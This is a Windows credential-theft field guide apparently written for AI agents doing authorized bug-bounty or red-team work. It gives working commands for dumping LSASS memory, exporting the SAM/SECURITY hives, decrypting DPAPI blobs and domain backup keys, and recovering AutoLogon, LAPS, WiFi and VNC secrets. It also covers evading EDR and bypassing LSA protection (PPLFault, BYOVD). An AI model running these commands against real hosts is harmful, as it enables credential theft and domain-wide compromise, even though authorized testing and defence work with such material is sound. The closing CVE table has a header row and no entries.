---
technology: "Windows secret stores (LSASS, SAM/SECURITY hives, LSA secrets, DPAPI)"
kind: bug-bounty-methodology
audience: ai-agent
family: windows
version: 1.2
provenance: "evidence-grounded (16 files; chains quoted from across the evidence base) + upstream: Microsoft Learn (credentials-protection-and-management incl. RunAsPPL; DPAPI CryptProtectData; 'DPAPI backup keys on AD domain controllers'; netsh wlan; autologon registry KB), gentilkiwi mimikatz wiki, Impacket secretsdump/dpapi docs. Commands sanitized where needed. Verified 2026-11-12. Supplement 2026-11-13: source: six2dez/pentest-book (post-exploitation/windows/README.md, no license — rewritten with attribution), accessed 2026-11-13; adds fallback hive locations, WDigest gate, registry-secret extras, lsassy/Dumpert tooling (WDigest registry key per Microsoft's WDigest documentation). Enrichment 2026-12-03: deepened phases with decision points, expected outputs, evidence standards; added protection-fingerprint phase, CVE table, noise discipline, LAPS/registry-store phase, coverage closeout, reporting, references; grounded against Microsoft Learn (Credential Guard, LSA protection 24H2, Windows LAPS, DPAPI backup keys), NVD advisories (CVE-2026-26155, CVE-2026-20854), Elastic Security Labs (PPLFault Feb 2026), Synacktiv (secretsdump internals), SpecterOps (SharpDPAPI docs), Google Threat Intelligence (ADFS DPAPI key recovery)."
last-refresh: 2026-12-03
---

Companion pages: [[windows-secrets|Windows secret stores]] — the human introduction. Tool notes live in the separate tools vault (Vaults/tools). Domain-controller-only attack paths (NTDS.DIT extraction, DCSync) live in the [[ntds]] unit — here we work the local stores; DCSync via mimikatz appears only where observed chains used it as the credential-recovery step.

---

# Windows secret stores — bug bounty methodology

**A post-exploitation field guide — v1.1 (2026-12-03)**

**In scope:** a Windows host where you hold a shell (user or SYSTEM, local or remote) and want every credential the host itself can recover. Covers: LSASS memory, SAM/SYSTEM/SECURITY registry hives, LSA secrets, DPAPI-protected blobs (browser passwords, RDP credentials, certificate private keys), Winlogon AutoLogon, Windows LAPS, wireless profiles, and supplementary registry stores (VNC, PuTTY, SNMP).

**Out of scope:** domain-controller-only extractions (NTDS.DIT, DCSync) — see the [[ntds]] unit. Active Directory Kerberos attacks (Kerberoasting, AS-REP roasting, delegation abuse) — see [[kerberos]]. Network-level credential capture (Responder, relay) — see [[ntlm]]. Linux/macOS credential stores.

**Audience:** bug bounty hunters and red teamers operating under an authorized program. Everything here assumes you have written permission, you respect the program's rules of engagement, and you avoid destructive or high-volume actions. Each extraction technique below is single-host, single-pass, and evidence-oriented. Registry modifications (WDigest, RunAsPPL changes) are explicitly gated — do not make them without authorization for persistent host changes.

---

## 1. The Windows credential model in one page

Windows caches every credential it has ever needed again — in a process you can dump, in registry hives you can copy, and in blobs any domain admin can decrypt by design. The security model's core property: **everything is decryptable by SYSTEM or a domain admin**, because that is the designed recovery path. The question after a foothold is never "is there more here" but "which store do I open first."

Three structural properties drive findings:

- **The stores cross-pollinate.** An LSASS dump contains DPAPI master keys; the SYSTEM hive decrypts SAM and LSA secrets; a user's password or the DC backup keys decrypt DPAPI blobs. Each store you open unlocks the next.
- **Secrets outlive their sessions.** AutoLogon passwords sit in the registry until changed; DPAPI blobs sit in profiles forever; SAM hashes persist across reboots. Only LSASS memory is wiped at reboot.
- **Protection is opt-in per component.** RunAsPPL (LSA protection) blocks LSASS dumping, Credential Guard virtualizes it — but both are off on most Server-era boxes, and even when LSASS is protected the hive/DPAPI/registry stores remain open.

Order of operations on a fresh admin shell: **LSASS** (best quality — cleartext, hashes, tickets, DPAPI keys all at once) → **hives** (guaranteed offline extraction) → **DPAPI** (needs a key you often just got from LSASS) → **registry extras** (AutoLogon, LAPS, wireless).

### Where the money is (triage priority)

| Priority | Store / Class | Typical shape on a compromised host | Typical severity |
|---|---|---|---|
| 1 | LSASS memory | Cleartext passwords, NT hashes, Kerberos TGTs, DPAPI master keys — from every session since boot | Critical |
| 2 | LSA secrets / AutoLogon | Service-account passwords and AutoLogon `DefaultPassword` in cleartext; machine account hash | Critical–High |
| 3 | SAM + SYSTEM hives | Local account NT hashes (`:500:` admin, all local users) | High |
| 4 | DPAPI blobs (user) | Saved browser passwords (Chrome/Edge Login Data), RDP `.rdg` files, credential-manager entries, certificate private keys | High |
| 5 | DPAPI domain backup keys | DA-level: unlock any user's DPAPI master keys across the entire domain — every blob falls | Critical |
| 6 | Windows LAPS | Current local-admin password in AD/Entra (rotated, but the current one is live) | High |
| 7 | Wireless profiles | WiFi PSKs in cleartext; WPA-Enterprise profiles leak auth-server identity | Medium |
| 8 | Registry extras | VNC passwords (reversible encoding), PuTTY proxy creds, SNMP community strings | Medium–Low |

Phase 0 tells you which stores are defended; Phases 1–5 extract from each; Phase 6 covers LAPS and registry extras.

---

## Phase 0 — Protection fingerprint

Goal: before you dump anything, determine which defenses are active. The protection posture decides your Phase 1 approach and whether LSASS is worth attempting at all.

### 0.1 RunAsPPL (LSA protection)

```powershell
(Get-ItemProperty HKLM:\SYSTEM\CurrentControlSet\Control\Lsa -Name RunAsPPL -ErrorAction SilentlyContinue).RunAsPPL
# 1 = enabled; 0 or absent = disabled
```

**Expected outputs:**
- **`1` (protected):** LSASS runs as PPL. Direct dump attempts (procdump, comsvcs, mimikatz `sekurlsa::`) return `ERROR kuhl_m_sekurlsa_acquireLSA ; Handle on memory (0x00000005)`. Pivot to: hive extraction (Phase 2), offline LSASS copies (forensic shares, crash dumps), or PPL bypass tooling if authorized.
- **`0` or absent (unprotected):** LSASS is dumpable. Proceed to Phase 1.

**Default states** (verified, Microsoft Learn): RunAsPPL is on by default for Windows 11 24H2+ (all device types including upgrades). On Windows 11 22H2, only clean installs meeting certain criteria got it. On Server 2019/2022, it is off unless explicitly configured. Most Server-era boxes in the field do not have it.

### 0.2 Credential Guard

```powershell
(Get-CimInstance -ClassName Win32_DeviceGuard -Namespace root\Microsoft\Windows\DeviceGuard).SecurityServicesRunning
# Contains '1' if Credential Guard is running
```

**Expected outputs:**
- **Credential Guard running:** LSASS secrets are virtualized — even a successful dump yields only encrypted blobs, not cleartext or hashes. NTLM hashes, Kerberos tickets, and DPAPI keys in LSASS memory are not recoverable. Pivot to: hive extraction, DPAPI with known passwords, registry stores. This is the strongest defense.
- **Not running:** LSASS memory is unprotected (or only PPL-protected, per 0.1).

**Default states** (verified): Credential Guard is enabled by default on Windows 11 22H2+ Enterprise/Education domain-joined (non-DC) devices meeting hardware requirements. The default enablement uses no UEFI lock, so it can be remotely disabled by an admin. It is not default on Server editions, Pro, or Home.

### 0.3 EDR and Defender awareness

Not a bypass guide — but know what will fire:

- **comsvcs.dll MiniDump:** detected by all major EDR platforms (Elastic, CrowdStrike, SentinelOne, Defender) with default rules. The `rundll32` → `comsvcs.dll` → `MiniDump` chain is a signature.
- **procdump on lsass.exe:** Defender ASR rule "Block credential stealing from the Windows local security authority subsystem" fires on this.
- **mimikatz on disk:** signature-detected universally; in-memory/reflective loading avoids disk signatures but `sekurlsa` module calls are behavior-detected.

Record which defenses are active — this affects which acquisition path you choose in Phase 1 and is part of the finding's context.

### 0.4 First-minutes checklist

```powershell
# Protection posture — run all four, record verbatim
(Get-ItemProperty HKLM:\SYSTEM\CurrentControlSet\Control\Lsa -Name RunAsPPL -EA SilentlyContinue).RunAsPPL
(Get-CimInstance Win32_DeviceGuard -Namespace root\Microsoft\Windows\DeviceGuard).SecurityServicesRunning
(Get-ItemProperty HKLM:\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest -Name UseLogonCredential -EA SilentlyContinue).UseLogonCredential
Get-MpComputerStatus | Select-Object RealTimeProtectionEnabled, AMServiceEnabled
```

| Check | Signal | Implication |
|---|---|---|
| RunAsPPL = 1 | LSASS protected | Phase 1 blocked without PPL bypass; pivot to Phase 2 |
| Credential Guard running | LSASS virtualized | LSASS extraction yields nothing useful; go straight to hives + DPAPI |
| WDigest UseLogonCredential = 1 | Cleartext caching ON | Phase 1 will yield plaintext passwords for future logons — unusually high value |
| Defender RTP enabled | Real-time AV active | Standard tooling will alert; plan acquisition accordingly |

---

## Phase 1 — LSASS: dump, then parse

Goal: extract every logon session's credentials from LSASS memory — cleartext passwords (where WDigest or reversible encryption is on), NT hashes, Kerberos tickets and keys, and DPAPI master keys.

**Preconditions:** local admin + SeDebugPrivilege. If RunAsPPL is on (Phase 0), direct dumps fail — see decision tree below. If Credential Guard is running, skip this phase entirely.

### 1.1 Acquisition

Pick by tooling present and detection posture; all produce a parseable minidump unless noted:

| Method | Command / action | Notes |
|---|---|---|
| Task Manager | lsass.exe → "Create dump file" | GUI-only; no binary drop; writes to `%TEMP%` |
| procdump | `procdump -accepteula -ma lsass.exe lsass.dmp` | Sysinternals signed; detected by ASR rules |
| comsvcs.dll | `rundll32 C:\windows\System32\comsvcs.dll, MiniDump <PID> C:\temp\lsass.dmp full` | No binary drop; heavily signature-detected |
| nanodump | Direct syscalls (SysWhispers2-based); invalid dump signature option | Avoids API hooks; `UNKNOWN` in Sysmon CallTrace |
| lsassy (remote) | `lsassy -d DOMAIN -u user -p 'pass' 198.51.100.20` | Dumps AND parses over SMB in one command; `-m <method>` selects dump method (comsvcs, procdump, nanodump, dumpert) |
| Dumpert (Outflank) | Direct syscalls, skips minidump APIs | Bypasses userland hook-based detections |
| mimikatz live | `privilege::debug` then `sekurlsa::logonpasswords` | Skips file entirely; signature-detected on disk |

Get the PID first: `tasklist /fi "imagename eq lsass.exe"`.

### 1.2 Parsing off-host

The observed chain, verbatim shape: the operator pulls `lsass.zip` from a forensic share, then:

```bash
pip3 install pypykatz
pypykatz lsa minidump lsass.DMP
# prints per-logon-session: usernames, NT hashes, cleartext (where reversible
# encryption is on), Kerberos keys/TGTs, and DPAPI master keys
```

**Expected output to triage** (in value order):
1. **Cleartext passwords** — immediate pivot credentials; rare on modern builds unless WDigest is enabled
2. **NT hashes** — pass-the-hash or crack offline (see [[ntlm]] unit)
3. **Kerberos keys/TGTs** — pass-the-key / overpass-the-hash for domain movement
4. **DPAPI master keys** — feed directly into Phase 4 (skip the key-derivation step)

### 1.3 Live with mimikatz

Needs SeDebugPrivilege — hence the standard opening `privilege::debug`:

```
mimikatz # privilege::debug
mimikatz # sekurlsa::logonpasswords    ; all logon sessions in LSASS memory
mimikatz # sekurlsa::ekeys             ; Kerberos keys (→ pass-the-key / overpass-the-hash)
mimikatz # sekurlsa::dpapi             ; DPAPI master keys held in memory
mimikatz # sekurlsa::wdigest           ; WDigest credentials (cleartext if UseLogonCredential=1)
```

### 1.4 WDigest — the cleartext gate

On Windows 8.1+ / Server 2012 R2+, WDigest no longer stores plaintext in LSASS by default. With admin, setting `UseLogonCredential` to `1` restores plaintext caching for every **future** logon:

```powershell
reg add HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest /v UseLogonCredential /t REG_DWORD /d 1 /f
```

**Gate:** this is a persistent host modification. Do NOT set it without explicit authorization for persistent changes. The finding is two-fold:

- **Read-only check (always safe):** if `UseLogonCredential` is already `1`, the host is caching cleartext — either legacy configuration or a prior attacker (itself reportable as an indicator of compromise). Capture the value as evidence.
- **Active test (authorized only):** set to `1`, wait for a real logon (service restart, interactive login), dump again. The new session's cleartext password appears in `sekurlsa::wdigest` output.

```powershell
# Check current state (read-only)
reg query HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest /v UseLogonCredential
# 0x1 = caching cleartext; 0x0 or "not found" = not caching
```

### 1.5 Defender-side facts

- **RunAsPPL:** non-protected processes get access denied on LSASS — mimikatz returning `0x00000005` is the fingerprint. Options then: Credential Guard aside, hive/LSA-secrets extraction still works, a driver-signed attack or `mimidrv` exists but is loud, and an LSASS dump taken by *the system itself* (forensic share, crash dump) parses fine offline. Check first: `(Get-ItemProperty HKLM:\SYSTEM\CurrentControlSet\Control\Lsa).RunAsPPL`.
- **PPL bypass state (verified, Elastic Security Labs Feb 2026):** PPLdump (itm4n) patched July 2022 — dead. PPLmedic archived September 2024 — dead. PPLFault (Gabriel Landau/Elastic) cloud-files kernel driver variant still works on several fully-patched mainstream Windows builds as of February 2026; Microsoft chose to only patch some builds. BYOVD (bring-vulnerable-kernel-driver, e.g. `PROCEXP152.sys` via PPLBlade) remains broadly viable.
- **Credential Guard** makes all dump techniques moot — secrets are hypervisor-encrypted.

Note what LSASS cannot give you: sessions that ended before the last boot, credentials that only touched the box before the last reboot, and hash-only (non-reversible) logons beyond the NT hash itself.

### 1.6 Decision tree

```
Is Credential Guard running?
  YES → skip Phase 1 entirely; go to Phase 2
  NO  → Is RunAsPPL on?
         YES → Can you get an existing dump (crash dump, forensic share)?
                YES → parse offline with pypykatz → triage output
                NO  → Is PPL bypass authorized?
                       YES → PPLFault / BYOVD → dump → parse
                       NO  → skip Phase 1; go to Phase 2
         NO  → Choose acquisition method by detection posture → dump → parse
```

### 1.7 Evidence capture

For every credential recovered from LSASS, record: **username**, **domain**, **credential type** (cleartext/NTLM/Kerberos/DPAPI key), **logon session ID**, and the dump **acquisition method**. Redact the actual credential values in reports to the minimum needed for proof (first/last 4 chars of a hash, `****` for cleartext). Screenshot or capture the pypykatz/mimikatz output section. The dump file itself is sensitive — handle per the program's evidence-handling rules.

---

## Phase 2 — SAM/SYSTEM/SECURITY hives

Goal: extract local account NT hashes (SAM), service-account passwords and machine-account material (SECURITY/LSA secrets), independently of LSASS. This always works when you have admin — no process protection blocks registry saves.

**Preconditions:** local admin. No RunAsPPL/Credential Guard dependency — hive extraction is the guaranteed fallback.

### 2.1 On-target extraction

```powershell
# observed form — from any admin shell:
reg save HKLM\sam C:\temp\sam.bak
reg save HKLM\system C:\temp\system.bak
reg save HKLM\security C:\temp\security.bak
# exfil the three files, then off-host:
```

```bash
impacket-secretsdump -sam sam.bak -system system.bak -security security.bak LOCAL
# LOCAL (uppercase) is the flag that means "these are files, not a target host"
```

pypykatz alternative (when Impacket is unavailable):

```bash
pypykatz registry --sam sam.bak --security security.bak system.bak
# SYSTEM hive is the positional argument; --sam and --security are optional flags
```

### 2.2 Remote extraction

When you hold admin SMB and do not want to stage files:

```bash
impacket-secretsdump 'DOMAIN/user:pass@198.51.100.20'
# authenticates over SMB/DCE, pulls SAM + LSA secrets (+ NTDS if it can, see ntds unit)
```

### 2.3 Fallback locations

When `reg save` is blocked or monitored, stale copies exist on disk that need no registry API:

| Path | Contents |
|---|---|
| `C:\Windows\repair\SAM` (and `SYSTEM`, `SECURITY`, `software`) | Installation-era copies |
| `C:\Windows\System32\config\RegBack\*` | Registry's own periodic backup |
| `C:\Windows\System32\config\*.sav` | Setup-time snapshots |

Any pair (hive + SYSTEM of roughly matching vintage) feeds the offline secretsdump above. Older copies are often good enough for local accounts that never rotate.

### 2.4 Output triage

**Decryptor note** (why SYSTEM travels with SAM): the SAM is encrypted with the LSA secret `SAMKey`/boot key scrambled across the SYSTEM hive; tools re-derive it, so a SAM file alone is inert. Always grab both.

Output to triage, in value order:

| Output line | What it is | Next step |
|---|---|---|
| `[*] DefaultPassword` | AutoLogon cleartext — see Phase 3 | Immediate pivot credential |
| Service account lines (`SCCM/acct$: aes256...`) | Service-account hashes/keys | Crack or pass-the-hash to the service |
| Machine account hash | Computer account NTLM | Silver ticket, S4U2Self (see [[kerberos]]) |
| `:500:` / `:1000:`+ NT hashes | Local account hashes | Crack or pass-the-hash (see [[ntlm]]) |
| `$DCC2$` / `$DCC$` lines | Cached domain credentials (MSCACHE, from the SECURITY hive) | Shuck against an NT wordlist (`-m 31600`/`31500`) or crack (`2100`/`1100`) — see [[ntlm]] |
| `DPAPI_SYSTEM` machine/user keys | Machine-level DPAPI decryption keys | Feed into Phase 4 for machine-scope blobs |

**Shucking note.** Everything this phase produces is also *wordlist material*: the SAM NT hashes and the DCC/DCC2 cached hashes can be fed as NT candidates (hashcat modes 27000/27100/31500/31600) against any NT-keyed capture from the same estate — a match proves password reuse without plaintext recovery, then PtH finishes it. Mode table, sourcing, and limits live in the hash-shucking supplement in [[ntlm]].

### 2.5 Configuration pair — access control

```powershell
# EXPECTED (secure) — non-admin shell: hive save is denied
reg save HKLM\sam C:\temp\sam.bak
# -> ERROR: Access is denied.

# FINDING (misconfigured) — a service or backup process that copies raw hives to
# an accessible share, or a scheduled task running as SYSTEM with writable output
# paths. The hives exist somewhere the current user can read them without admin.
dir C:\Windows\repair\SAM
dir C:\Windows\System32\config\RegBack\SAM
# Either returning content from a non-admin shell = finding (hive copy accessible)
```

### 2.6 Evidence capture

Record: extraction method (reg save / remote secretsdump / fallback copy), which hives were obtained, and the full secretsdump output (redacted — hash values truncated, cleartext passwords masked). The finding is "local account hashes extractable" (High) or "service-account cleartext in LSA secrets" (Critical–High).

---

## Phase 3 — LSA secrets and AutoLogon

Goal: recover service-account passwords, the machine account, and — the high-value target — AutoLogon cleartext credentials.

LSA secrets live in the SECURITY hive; you already have them if Phase 2 ran — look for the `[*] DefaultPassword` block.

### 3.1 What AutoLogon is and why it hands you a domain password

The registry's Winlogon AutoLogon entry (`HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`: `AutoAdminLogon=1`, `DefaultDomainName`, `DefaultUserName`, `DefaultPassword`) stores the password **in cleartext** because winlogon.exe must type it at boot — Microsoft's own autologon documentation warns of exactly this. Machines configured for kiosk/service-console auto-sign-in hand you a domain password.

### 3.2 Direct registry check (any privilege level)

```powershell
# Read-only, works from a user shell — no admin needed for HKLM read
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AutoAdminLogon
```

**Expected outputs:**
- `DefaultPassword` with a value = **finding** (cleartext credential, potentially domain-scoped).
- `AutoAdminLogon = 1` with no `DefaultPassword` = the password may be stored as an LSA secret instead (requires admin + secretsdump to extract).
- Values absent = AutoLogon not configured.

### 3.3 Enumeration-first variant

Observed — winPEAS finds it from a user shell:

```text
[+] Looking for AutoLogon credentials
    Some AutoLogon credentials were found!!
    DefaultPassword : <cleartext>
```

Seatbelt equivalent: `Seatbelt.exe WindowsAutoLogon`.

Live mimikatz equivalent: `lsadump::secrets` (needs admin + debug).

One observed engagement frames the finding well: the autologon account's profile existing on a *second* host tells you the credential works there too.

### 3.4 Pivot validation

After recovering an AutoLogon or LSA-secret credential, validate scope:

```bash
# Verify the credential is live against another host (single request, not a sweep)
nxc smb 198.51.100.21 -u 'svc_kiosk' -p 'recovered_password' -d CORP
# [+] = valid; (Pwn3d!) = admin on that host too
```

### 3.5 Evidence capture

Record: the registry path or secretsdump output line, the recovered username/domain, and whether the credential is valid on additional hosts. Severity is High (cleartext domain credential) to Critical (if the account has admin rights on other hosts or is a service account with broad access).

---

## Phase 4 — DPAPI: blob hunting and key derivation

Goal: decrypt DPAPI-protected secrets — browser saved passwords, RDP credentials, certificate private keys, credential-manager entries.

**Preconditions:** user context (for that user's blobs) OR admin/SYSTEM (for all users). Decryption requires a key: the user's password, their NT hash, a DPAPI master key from LSASS (Phase 1), or the domain backup keys (DA-level).

### 4.1 Blob locations

| Path | Contains |
|---|---|
| `%APPDATA%\Microsoft\Credentials\<GUID>` | Credential blobs (RDP/credman) |
| `%APPDATA%\Microsoft\Protect\<SID>\<GUID>` | User master keys |
| `C:\ProgramData\Microsoft\Crypto\RSA\MachineKeys` | Machine-key material |
| `%LOCALAPPDATA%\Microsoft\Edge\User Data\Default\Login Data` | Edge saved passwords (SQLite) |
| `%LOCALAPPDATA%\Google\Chrome\User Data\Default\Login Data` | Chrome saved passwords (SQLite) |
| `%APPDATA%\Microsoft\Crypto\RSA\<SID>\` | CAPI certificate private keys |
| `%APPDATA%\Microsoft\Crypto\Keys\` | CNG certificate private keys |

### 4.2 Live with mimikatz

The observed chains, verbatim module usage:

```
; unlock cached master keys with the user's password or NT hash:
mimikatz # dpapi::masterkey /in:%APPDATA%\Microsoft\Protect\<SID>\<guid> /sid:<SID> /password:<pw>
; then decrypt a credential blob with the unlocked key context:
mimikatz # dpapi::cred /in:51AB168BE4BDB3A603DADE4F8CA81290 /sid:S-1-5-21-...-1001
; private-key flavor (observed): machine RSA key material
mimikatz # dpapi::capi /in:"C:\Users\Administrator\AppData\Roaming\Microsoft\Crypto\RSA\S-1-5-..."
; saved browser logins (observed): Chrome/Edge user-data path, works for Edge too
mimikatz # dpapi::chrome /in:c:\Users\bob.wood\appdata\local\microsoft\edge\userda~1\Default
```

In practice `sekurlsa::dpapi` (Phase 1) first — master keys already in LSASS make `/password` unnecessary.

### 4.3 Offline with Impacket

The observed chain:

```bash
# 1) unlock the master key with the user's SID + password (or -key with a raw key):
impacket-dpapi masterkey -file 08949382-134f-4c63-b93c-ce52efc0aa88 \
    -sid S-1-5-21-... -password 'UserPw'
#    -> prints/derives the master key material
# 2) decrypt the credential blob with that key:
impacket-dpapi credential -file 772275FAD58525253490A9B0039791D3 -key <derived-key>
```

### 4.4 SharpDPAPI triage (automated sweep)

SharpDPAPI's `triage` command automatically processes credentials + vaults + RDG files + certificates in one pass for all accessible user profiles:

```
# From a SYSTEM shell — auto-retrieves DPAPI_SYSTEM for machine masterkey decryption
SharpDPAPI.exe triage

# With a known masterkey GUID:SHA1 mapping (from sekurlsa::dpapi output):
SharpDPAPI.exe triage /guid:{<GUID>}:<SHA1>

# With the domain backup key (DA-level — decrypts all users):
SharpDPAPI.exe triage /pvk:domain_backup.pvk
```

SharpDPAPI vs mimikatz: SharpDPAPI automates the multi-step mimikatz workflow into a single triage pass across all profiles. Use mimikatz for targeted blob decryption; use SharpDPAPI for comprehensive sweep.

### 4.5 Certificate private keys

A confirmed attack path: certificate private keys are DPAPI-encrypted under `%APPDATA%\Microsoft\Crypto\RSA` (CAPI) and `%APPDATA%\Microsoft\Crypto\Keys` (CNG). Decrypting them enables:

- **ADFS token-signing key recovery** — Google Threat Intelligence documented recovering ADFS signing keys via Machine DPAPI + `DPAPI_SYSTEM` LSA secret, enabling SAML token forgery (Golden SAML).
- **Code-signing certificate theft** — export the private key for signing malicious binaries.
- **Client certificate impersonation** — authenticate as the certificate's subject.

```
# SharpDPAPI: decrypt and export certificate private keys
SharpDPAPI.exe certificates

# mimikatz: patch CryptoAPI in-memory for non-exportable keys
mimikatz # crypto::capi
mimikatz # crypto::cng
```

### 4.6 The domain skeleton key — domain backup keys

Each domain's DPAPI backup keys are generated once at domain creation and held by the DCs. Microsoft documents that there is **no officially supported way to rotate them** — compromise requires creating a new domain and migrating users. As Domain Admin:

```
# mimikatz — export the domain backup key
mimikatz # lsadump::backupkeys /system:<dc> /export
# -> writes domain_backup.pvk

# Then unlock ANY user's master keys across the domain:
mimikatz # dpapi::masterkey /in:<user_masterkey> /pvk:domain_backup.pvk
```

```bash
# Impacket alternative — export domain backup keys
impacket-dpapi backupkeys --export -t 'DOMAIN/admin:password@198.51.100.10'
```

Treat DA on any host as domain-wide DPAPI compromise. This is the designed recovery path.

### 4.7 Decision tree

```
Do you have DPAPI master keys from LSASS (Phase 1)?
  YES → feed directly to dpapi::cred / SharpDPAPI triage — no password needed
  NO  → Do you have the user's password or NT hash?
         YES → dpapi::masterkey /password: or /hash: → then decrypt blobs
         NO  → Do you have DA / domain backup keys?
                YES → dpapi::masterkey /pvk:backup.pvk → unlock everything
                NO  → DPAPI blobs are inert without a key; note them as "encrypted,
                       key not recovered" and move on
```

### 4.8 Evidence capture

For each decrypted blob: record the **blob path**, **credential type** (browser password, RDP, certificate), **target** (URL/hostname the credential protects), and **decryption method** (which key source). Browser passwords: capture the URL + username, redact the password. Certificate keys: capture the subject and issuer, not the private key material. Severity scales with what the credential protects — a browser-saved password for an internal admin panel is High; a WiFi PSK is Medium.

---

## Phase 5 — Wireless profiles

Goal: recover WiFi PSKs and enterprise authentication details from stored wireless profiles.

**Preconditions:** local admin on most builds (some older builds allow user-context access).

```powershell
netsh wlan show profiles
netsh wlan show profile name="CorpWiFi" key=clear
# "Key Content" line = the PSK, in clear, for any profile on the machine
```

**Expected outputs:**
- **WPA-PSK profiles:** the `Key Content` field shows the plaintext PSK. Finding value: SSID+PSK reuse across sites, guest network access, lateral into segmented networks.
- **WPA-Enterprise profiles:** the profile XML reveals the authentication server name, EAP method, and certificate requirements — reconnaissance intelligence even without a credential.
- **No profiles / access denied:** the host has no stored wireless config, or the shell lacks privileges. Note and move on.

**Evidence:** capture the profile name, SSID, authentication type, and key content (redacted in report). One `netsh wlan export profile folder=C:\temp` saves all profiles as XML for offline review.

---

## Phase 6 — Additional registry stores and LAPS

Goal: sweep the remaining credential stores that do not fit the LSASS/hive/DPAPI workflow.

### 6.1 Windows LAPS

Windows LAPS (native since Windows 11 22H2 / Server 2025) replaces legacy LAPS. It stores the current local-admin password in AD (attribute `msLAPS-Password`, optionally encrypted — default decryptor: Domain Admins) or Entra ID. Legacy LAPS used the cleartext `ms-Mcs-AdmPwd` attribute and is deprecated as of Windows 11 23H2.

```powershell
# Query Windows LAPS password from AD (requires Read permission on the attribute)
Get-LapsADPassword -Identity HOSTNAME -AsPlainText
# -> shows Account, Password, ExpirationTimestamp

# Legacy LAPS (if still deployed)
Get-ADComputer HOSTNAME -Properties ms-Mcs-AdmPwd | Select-Object ms-Mcs-AdmPwd
```

**Decision point:** if the target domain uses LAPS but your current account cannot read the attribute, note it as "LAPS deployed, password not readable with current privileges" — the finding is about whether LAPS ACLs are correctly scoped, not about breaking LAPS itself. If legacy LAPS (`ms-Mcs-AdmPwd`) is deployed alongside or instead of Windows LAPS, that is itself a finding — the cleartext attribute is a weaker storage model.

### 6.2 VNC / PuTTY / SNMP registry stores

```powershell
# VNC password (reversible DES encoding, not a hash — tools decode it instantly)
reg query HKCU\Software\ORL\WinVNC3 /v Password
reg query HKCU\Software\TightVNC\Server /v Password
reg query HKLM\Software\RealVNC\WinVNC4 /v Password

# PuTTY sessions (proxy credentials, SSH key paths)
reg query HKCU\Software\SimonTatham\PuTTY\Sessions /s

# SNMP community strings
reg query HKLM\SYSTEM\CurrentControlSet\Services\SNMP\Parameters\ValidCommunities
```

### 6.3 Generic registry sweep

One command that catches AutoLogon (Phase 3), VNC, PuTTY proxy credentials, and anything else storing passwords in registry strings:

```powershell
reg query HKCU /f password /t REG_SZ /s
reg query HKLM /f password /t REG_SZ /s
```

**Noise warning:** these commands can produce large output on some systems. Review results for actual credentials; most hits are configuration keys that mention "password" in their name without storing one. Triage by value content, not key name.

---

## Noise discipline — what NOT to do

| Action | Why not | What to do instead |
|---|---|---|
| Running mimikatz on disk without obfuscation | Signature-detected universally; burns the shell | Use in-memory execution, or parse dumps offline with pypykatz |
| Setting WDigest `UseLogonCredential=1` without authorization | Persistent host modification; detectable by EDR/SIEM rules | Check the current value first (read-only); only set it with explicit persistent-change authorization |
| Dumping LSASS repeatedly | Each dump is a detection event; one is enough | Dump once, parse offline, extract everything in one pass |
| Running `reg query /s` on the entire registry | Massive output, slow, noisy in audit logs | Target specific keys: Winlogon, VNC, PuTTY, SNMP |
| Attempting PPL bypass when hives are sufficient | PPL bypass tools are loud (kernel driver loads, `mimidrv`) | If you only need hashes, `reg save` + secretsdump gets them without touching LSASS |
| Exfiltrating raw LSASS dumps over the network uncompressed | Large file, detectable transfer pattern | Compress first; prefer parsing on-host or using lsassy's remote parse |
| Cracking hashes on-target | CPU load, anomalous behavior | Exfil hashes, crack offline with hashcat |

**Single-pass principle:** dump once, extract once, pivot from results. Each interaction with LSASS, hives, or DPAPI is a detection opportunity. Plan the extraction chain before executing it.

---

## 7. Reporting for bug bounty

Structure every credential-extraction finding the same way:

1. **Title — impact first.** "Domain service-account password recovered in cleartext from AutoLogon registry (SYSTEM-level access on HOST01)" beats "Credential found".
2. **Preconditions.** Shell type (user/admin/SYSTEM), how obtained, host identity.
3. **Steps / PoC.** Exact commands run, with the output (redacted). One step per extraction.
4. **Evidence.** Redacted tool output — show enough to prove the credential type and scope without exposing the full value. Never include cleartext passwords unredacted in a report.
5. **Blast radius.** Where the recovered credential works: same host only (local account), other hosts (domain account), or domain-wide (DA, DPAPI backup keys). This is what separates a Medium from a Critical.
6. **Remediation.** Host-specific: enable RunAsPPL/Credential Guard, remove AutoLogon, rotate the exposed credential, deploy Windows LAPS, restrict DPAPI backup key access.

**Severity rules of thumb:**

| Finding | Typical severity |
|---|---|
| Domain admin credentials from LSASS/hives | Critical |
| Domain service-account cleartext from AutoLogon/LSA secrets | Critical–High |
| DPAPI domain backup key recovery (DA-level) | Critical |
| Local admin NT hash (single host) | High |
| Browser-saved credentials for internal resources | High |
| WiFi PSK / VNC password | Medium |
| WDigest already enabled (indicator of prior compromise) | Medium (+ IOC flag) |
| LAPS password readable by unprivileged account | High |

### MITRE ATT&CK cross-reference

| Technique ID | Name | Where tested |
|---|---|---|
| T1003.001 | OS Credential Dumping: LSASS Memory | Phase 1 |
| T1003.002 | OS Credential Dumping: Security Account Manager | Phase 2 |
| T1003.004 | OS Credential Dumping: LSA Secrets | Phase 2, Phase 3 |
| T1003.005 | OS Credential Dumping: Cached Domain Credentials | Phase 2 (secretsdump) |
| T1555.003 | Credentials from Password Stores: Web Browsers | Phase 4 (dpapi::chrome) |
| T1555.004 | Credentials from Password Stores: Windows Credential Manager | Phase 4 (dpapi::cred) |
| T1552.001 | Unsecured Credentials: Credentials in Files | Phase 2.3 (hive fallbacks) |
| T1552.002 | Unsecured Credentials: Credentials in Registry | Phase 3, Phase 6 |

---

## CVE quick table (verified)

Credential-store-adjacent CVEs that define live techniques or represent current-year attack surface:

| Component | CVE | Problem | Relevance |
|---|---|---|---|
